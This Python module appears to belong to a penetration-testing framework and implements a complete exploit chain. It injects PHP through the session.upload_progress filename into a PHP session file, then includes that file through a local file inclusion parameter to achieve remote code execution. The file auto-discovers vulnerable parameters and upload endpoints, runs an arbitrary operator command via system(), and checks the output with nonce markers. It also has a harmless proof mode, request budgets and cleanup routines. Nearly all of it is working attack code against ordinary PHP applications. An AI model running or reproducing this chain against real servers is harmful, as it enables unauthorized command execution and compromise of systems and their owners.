from __future__ import annotations

import base64
import re
import uuid
from urllib.parse import parse_qsl, quote, quote_plus, urljoin, urlsplit
from typing import Any

from ..netpolicy import PolicyError
from .base import BaseChain, ChainBudgetExceeded, ChainContext, ChainResult

_SAFE_TOKEN = re.compile(r"^[A-Za-z0-9_.\[\]-]{1,64}$")
_SAFE_SID = re.compile(r"^[A-Za-z0-9]{1,64}$")
DEFAULT_SESSION_DIRS = ["/var/lib/php/sessions", "/tmp", "/var/lib/php/session", "/var/lib/php/mod_php/sessions", "."]
DEFAULT_PARAMS = ["page", "file", "path", "doc", "view", "include", "template", "lang"]


def build_multipart(fields: list[tuple[str, str | None, bytes]], boundary: str) -> bytes:
    out = bytearray()
    for name, filename, data in fields:
        if not _SAFE_TOKEN.match(name):
            raise ValueError(f"Unsafe multipart field name: {name!r}")
        out += f"--{boundary}\r\n".encode()
        if filename is not None:
            # filename is either operator-controlled safe text or base64 PHP (no quotes/CRLF).
            if '"' in filename or "\r" in filename or "\n" in filename:
                raise ValueError("Filename contains quote or newline")
            out += (f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'
                    'Content-Type: application/octet-stream\r\n\r\n').encode("latin-1")
        else:
            out += f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode("latin-1")
        out += data + b"\r\n"
    out += f"--{boundary}--\r\n".encode()
    return bytes(out)


def _set_query_param(base_url: str, param: str, value_template: str) -> str:
    sp = urlsplit(base_url)
    pairs = [(k, v) for k, v in parse_qsl(sp.query, keep_blank_values=True) if k != param]
    qs_other = "&".join(f"{quote_plus(k)}={quote_plus(v)}" for k, v in pairs)
    tail = f"{quote_plus(param)}={value_template}"
    q = f"{qs_other}&{tail}" if qs_other else tail
    return f"{sp.scheme}://{sp.netloc}{sp.path or '/'}?{q}"


class SessionLFIChain(BaseChain):
    description = "session.upload_progress filename injection into session file + application LFI include"
    prerequisites = [
        "session.upload_progress.enabled=On",
        "upload progress data persisted in session file (typically session.upload_progress.cleanup=Off; PHP default is On)",
        "application LFI sink (include/require with controllable path)",
        "readable session file path (session save_path)",
    ]
    lab_verified = True
    notes = ("Non-blind HTTP output verification; arbitrary command length via base64 (no 14-byte UAF carrier limit); "
             "independent of CVE patch floor. Default auto_cleanup performs self-unlink and re-includes to verify removal.")

    def __init__(self, proof_only: bool = False) -> None:
        self.proof_only = proof_only
        if proof_only:
            self.name = "session-lfi-proof"
            self.required_action = "confirm"
            self.description = "Harmless PHP echo-nonce proof of code execution via session upload_progress + LFI"
        else:
            self.name = "session-lfi"
            self.required_action = "exploit"

    @staticmethod
    def _proof_php(nonce: str, inner_nonce: str) -> str:
        # Full marker prefix 'JLF_<nonce>_S' never appears contiguously in raw PHP source:
        # static file download cannot produce a false-positive match.
        return (f"<?php $m='JLF_'.'{nonce}'; echo $m.'_S'; "
                f"echo '{inner_nonce}'; echo $m.'_E'; ?>")

    @staticmethod
    def _command_php(nonce: str, command: str) -> str:
        b64 = base64.b64encode(command.encode("utf-8")).decode("ascii")
        php = (f"<?php $m='JLF_'.'{nonce}'; echo $m.'_S'; "
               f"system(base64_decode('{b64}')); echo $m.'_E'; ?>")
        if len(php.encode()) > 1800:
            raise ValueError(
                f"PHP payload is {len(php)} bytes (>1800 limit for a single multipart filename header). "
                "Use a shorter command or stage commands via a script file on authorized targets.")
        return php

    def _candidate_templates(self, url: str, lfi_urls: list[str] | None,
                             lfi_param: str | None, max_templates: int,
                             context: ChainContext) -> tuple[list[str], int]:
        if lfi_urls:
            tpls = []
            for t in lfi_urls:
                if "{path}" in t:
                    tpls.append(t)
                elif "FUZZ" in t:
                    tpls.append(t.replace("FUZZ", "{path}"))
                else:
                    raise ValueError(f"--lfi-url must contain '{{path}}' or FUZZ placeholder: {t}")
            return tpls[:max_templates], len(tpls[:max_templates])

        if lfi_param:
            return [_set_query_param(url, lfi_param, "{path}")], 1

        # Bounded same-origin Auto-LFI discovery (HTML links/forms only, no brute-force wordlist storm).
        discovered: list[str] = []
        php_paths: list[str] = []
        r = context.request("GET", url)
        base_host = (urlsplit(url).hostname or "").lower()
        if r.status and r.body:
            html = r.text[:524288]
            hrefs = re.findall(r"""(?:href|action)\s*=\s*['"]([^'"]+)['"]""", html, flags=re.I)
            for h in hrefs:
                abs_u = urljoin(url, h.replace("&amp;", "&"))
                sp = urlsplit(abs_u)
                if (sp.hostname or "").lower() != base_host or sp.scheme not in ("http", "https"):
                    continue
                if "?" in abs_u:
                    for k, _ in parse_qsl(sp.query):
                        if _SAFE_TOKEN.match(k):
                            cand = _set_query_param(abs_u, k, "{path}")
                            if cand not in discovered:
                                discovered.append(cand)
                if sp.path.endswith(".php") and abs_u not in php_paths:
                    php_paths.append(f"{sp.scheme}://{sp.netloc}{sp.path}")

        clean_base = f"{urlsplit(url).scheme}://{urlsplit(url).netloc}{urlsplit(url).path or '/'}"
        targets_base = [clean_base] + [p for p in php_paths if p != clean_base][:5]
        for b in targets_base:
            for p in DEFAULT_PARAMS:
                cand = _set_query_param(b, p, "{path}")
                if cand not in discovered:
                    discovered.append(cand)
        capped = discovered[:max_templates]
        return capped, len(discovered)

    def _plant(self, context: ChainContext, upload_url: str, sid: str,
               php_code: str, file_field: str, progress_value: str) -> int:
        boundary = "JLFB" + uuid.uuid4().hex[:12]
        body = build_multipart([
            ("PHP_SESSION_UPLOAD_PROGRESS", None, progress_value.encode()),
            (file_field, php_code, b"Z"),
        ], boundary)
        r = context.request("POST", upload_url, body=body, headers={
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "Cookie": f"PHPSESSID={sid}",
        })
        return r.status

    def _include(self, context: ChainContext, lfi_url: str) -> Any:
        # Intentionally NO session Cookie on the LFI trigger: if the LFI page calls
        # session_start(), it starts a fresh anonymous session instead of locking or
        # overwriting our poisoned session file at request shutdown.
        return context.request("GET", lfi_url)

    def _execute_impl(self, *, url: str,
                      context: ChainContext, command: str | None = None,
                      lfi_urls: list[str] | None = None,
                      lfi_param: str | None = None,
                      session_dirs: list[str] | None = None,
                      file_field: str = "file",
                      progress_value: str = "x",
                      max_templates: int = 30,
                      auto_cleanup: bool = True,
                      upload_urls: list[str] | None = None,
                      auto_discover: bool = True) -> ChainResult:
        if self.proof_only and command is not None:
            raise ValueError("proof_only confirmation chain never accepts a command parameter")
        effective_command = command if command is not None else "id"
        if not _SAFE_TOKEN.match(file_field) or not re.match(r"^[A-Za-z0-9]{1,32}$", progress_value):
            raise ValueError("file_field/progress_value contain unsafe characters")

        dirs: list[str] = []
        for d in (session_dirs or []) + DEFAULT_SESSION_DIRS:
            raw_d = d.strip()
            if raw_d == ".":
                d = "."
            else:
                d = raw_d.rstrip("/") or "/tmp"
                if not d.startswith("/") or ".." in d.split("/"):
                    raise ValueError(f"session_dir must be an absolute path or '.' (current dir): {d!r}")
            if d not in dirs:
                dirs.append(d)
        dirs = dirs[:6]

        writers: list[str] = []
        for w in (upload_urls or []) + [url]:
            w = (w or "").strip()
            if w and w not in writers:
                writers.append(w)

        templates: list[str] = []
        found_count = 0
        if lfi_urls or lfi_param:
            templates, found_count = self._candidate_templates(
                url, lfi_urls, lfi_param, max_templates, context)
        else:
            if auto_discover:
                try:
                    from ..discover import discover_attack_surface
                    surf = discover_attack_surface(context.client, url, max_endpoints=30, max_post_probes=8)
                    for w in surf.get("writer_endpoint_candidates", []):
                        if w not in writers:
                            writers.append(w)
                    templates = list(surf.get("lfi_candidates", []))[:max_templates]
                    found_count = len(templates)
                except ChainBudgetExceeded:
                    raise
                except Exception:
                    templates = []
            if not templates:
                templates, found_count = self._candidate_templates(
                    url, None, None, max_templates, context)

        writers = writers[:3]
        planted_pairs: list[tuple[str, str]] = []
        attempts = 0
        include_http_200 = 0
        include_error_seen = False
        last_lfi_status = 0
        budget_stopped = False

        for w_url in writers:
            for sdir in dirs:
                for tpl in templates:
                    try:
                        context.op_timeout()
                        budget = context.client.budget
                        if budget is not None and context.client.max_requests is not None:
                            if budget["count"] + 2 > context.client.max_requests:
                                budget_stopped = True
                                break
                    except ChainBudgetExceeded:
                        budget_stopped = True
                        break

                    sid = "jlf" + uuid.uuid4().hex[:23]
                    if not _SAFE_SID.match(sid):
                        raise ValueError("bad sid")
                    planted_pairs.append((w_url, sid))
                    nonce = uuid.uuid4().hex[:16]
                    inner_nonce = uuid.uuid4().hex[:16]
                    php_code = (self._proof_php(nonce, inner_nonce) if self.proof_only
                                else self._command_php(nonce, effective_command))

                    sess_file = f"sess_{sid}" if sdir == "." else f"{sdir}/sess_{sid}"
                    lfi_full = tpl.replace("{path}", quote(sess_file, safe="/"))
                    try:
                        self._plant(context, w_url, sid, php_code, file_field, progress_value)
                        r2 = self._include(context, lfi_full)
                    except ChainBudgetExceeded:
                        budget_stopped = True
                        break
                    except PolicyError:
                        raise
                    attempts += 1
                    last_lfi_status = r2.status
                    if r2.status == 200:
                        include_http_200 += 1
                    low = r2.body[:262144]
                    if b"for inclusion" in low or b"Failed opening" in low or b"No such file or directory" in low:
                        include_error_seen = True

                    pat = re.compile(rb"JLF_" + nonce.encode() + rb"_S(.*?)JLF_" + nonce.encode() + rb"_E", re.S)
                    m = pat.search(r2.body)
                    if m and (not self.proof_only or m.group(1).strip() == inner_nonce.encode()):
                        proof_txt = m.group(1).decode("utf-8", "replace").strip()
                        cleanup_info: dict[str, Any] = {
                            "attempted": False, "verified_removed": False,
                            "residual_session_id": None, "session_file": sess_file,
                        }
                        if auto_cleanup:
                            cleanup_info = self._cleanup_verified(
                                context, w_url, tpl, sess_file, sid, file_field,
                                progress_value, nonce)
                        else:
                            cleanup_info["residual_session_id"] = sid
                            cleanup_info["note"] = "auto_cleanup disabled; session file may persist until PHP session GC"

                        neut = self._neutralize_other_sessions(
                            context, planted_pairs, sid, file_field, progress_value)
                        cleanup_info["neutralized_prior_attempt_sessions"] = neut
                        if neut:
                            cleanup_info["note"] = (cleanup_info.get("note", "")
                                                    + f" Also overwrote {neut} earlier attempt session entries with plain text (no PHP code).")

                        return ChainResult(
                            chain=self.name, target=url, status="CONFIRMED", rce_confirmed=True,
                            command=None if self.proof_only else effective_command,
                            proof=proof_txt[:4000],
                            details=("Verified PHP code execution via exact random nonce match (no OS command executed)."
                                     if self.proof_only else
                                     "Verified command output marker match over HTTP."),
                            matched_lfi_template=tpl, session_dir=sdir, upload_endpoint=w_url,
                            attempts=attempts, diagnostics={
                                "auto_lfi_candidates_generated": found_count,
                                "writer_candidates_tried": len(writers),
                                "templates_tried": len(templates),
                                "include_http_200_count": include_http_200,
                                "include_error_seen": include_error_seen,
                            },
                            cleanup=cleanup_info,
                        )
                if budget_stopped:
                    break
            if budget_stopped:
                break

        if self.proof_only:
            details = (
                f"Harmless nonce proof NOT confirmed after {attempts} attempts. "
                "Chain A prerequisites were not all satisfied on this target. "
            )
        else:
            details = f"Command output marker NOT confirmed after {attempts} attempts. "

        if include_error_seen:
            details += (
                "Diagnostic: LFI include errors were observed (sink appears to include user path), but our "
                "session file payload was not executed/readable - most consistent with session.upload_progress.cleanup=On "
                "(PHP default) or wrong session save_path (try --session-dir)."
            )
        else:
            details += (
                f"Diagnostic: last LFI HTTP status={last_lfi_status}, templates tried={len(templates)}. Either no LFI "
                "sink at tested parameters (--lfi-url with {path} placeholder recommended), wrong session save_path, "
                "session.upload_progress disabled, or cleanup=On. "
            )
        details += "No OOM was sent and no webshell file was written."
        if budget_stopped:
            details += " Stopped early due to request/deadline budget."
        neut_fail = self._neutralize_other_sessions(
            context, planted_pairs, None, file_field, progress_value)
        return ChainResult(
            chain=self.name, target=url, status="PREREQ_NOT_MET",
            rce_confirmed=False, command=None if self.proof_only else effective_command,
            proof="", details=details,
            attempts=attempts,
            diagnostics={"auto_lfi_candidates_generated": found_count,
                         "include_http_200_count": include_http_200,
                         "include_error_seen": include_error_seen},
            cleanup={"attempted": False, "verified_removed": None,
                     "neutralized_attempt_sessions": neut_fail,
                     "note": ("No payload confirmed executing. "
                              f"Overwrote {neut_fail} attempted session entries with plain text (no PHP code) "
                              "so any leftover session files are inert until PHP session GC.")},
        )

    def _neutralize_other_sessions(self, context: ChainContext, planted: list[tuple[str, str]],
                                   skip_sid: str | None, file_field: str,
                                   progress_value: str) -> int:
        """Overwrite earlier attempt sessions with plain text filenames (no PHP code).

        Works without LFI via normal upload_progress handling; bounded by remaining budget.
        """
        count = 0
        seen: set[tuple[str, str]] = set()
        for w_url, sid in planted:
            if sid == skip_sid or (w_url, sid) in seen:
                continue
            seen.add((w_url, sid))
            try:
                budget = context.client.budget
                if budget is not None and context.client.max_requests is not None:
                    if budget["count"] + 3 > context.client.max_requests:
                        break
                context.op_timeout()
                st = self._plant(context, w_url, sid, "neutralized.txt", file_field, progress_value)
                if 200 <= st < 400:
                    count += 1
            except ChainBudgetExceeded:
                break
            except PolicyError:
                break
            except Exception:
                continue
        return count

    def _cleanup_verified(self, context: ChainContext, upload_url: str, tpl: str,
                          sess_file: str, sid: str, file_field: str,
                          progress_value: str, old_nonce: str) -> dict[str, Any]:
        clean_nonce = uuid.uuid4().hex[:12]
        # Marker built by concatenation so raw source cannot trigger our check.
        clean_php = (f"<?php @unlink(__FILE__); echo 'JLFC'.'LEAN_{clean_nonce}'; ?>")
        clean_marker = f"JLFCLEAN_{clean_nonce}".encode()
        lfi_full = tpl.replace("{path}", quote(sess_file, safe="/"))
        try:
            self._plant(context, upload_url, sid, clean_php, file_field, progress_value)
            r1 = self._include(context, lfi_full)
            marker_seen = clean_marker in r1.body
            # Re-include once more to verify the old payload/marker is gone (guards opcache/stale reads).
            r2 = self._include(context, lfi_full)
            old_gone = b"JLF_" + old_nonce.encode() + b"_S" not in r2.body
            verified = bool(marker_seen and old_gone)
            return {
                "attempted": True,
                "cleanup_marker_seen": marker_seen,
                "verified_removed": verified,
                "residual_session_id": None if verified else sid,
                "session_file": sess_file,
                "note": ("session file self-unlinked and payload absence re-verified via second include"
                         if verified else
                         "cleanup NOT verified - residual session_id retained for manual cleanup; PHP session GC may remove it"),
            }
        except Exception as exc:
            return {
                "attempted": True, "verified_removed": False,
                "residual_session_id": sid, "session_file": sess_file,
                "note": f"cleanup request error: {exc}",
            }
